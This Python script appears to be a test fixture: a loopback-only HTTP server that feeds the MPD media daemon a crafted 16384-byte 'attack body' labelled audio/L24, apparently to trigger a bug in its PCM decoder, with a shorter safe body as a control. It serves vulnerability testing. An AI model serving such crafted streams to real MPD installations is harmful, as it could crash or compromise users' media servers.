#!/usr/bin/env python3
"""Loopback-only audio/L24 source for the MPD daemon test.

Serves a 16384-byte attack body or a 4092-byte safe body (`/safe`) with an
RFC 2586 audio/L24 MIME type, so MPD's curl input picks the PCM decoder.
Never binds beyond 127.0.0.1.
"""
import argparse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

BODY = bytes(bytearray((0x41, 0x42, 0x44) * (16384 // 3))) + b"\x41"
SAFE_BODY = BODY[:4092]


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = SAFE_BODY if self.path.startswith("/safe") else BODY
        self.send_response(200)
        self.send_header("Content-Type", "audio/L24;rate=44100;channels=1")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Accept-Ranges", "bytes")
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=18444)
    args = ap.parse_args()
    ThreadingHTTPServer(("127.0.0.1", args.port), Handler).serve_forever()


if __name__ == "__main__":
    main()
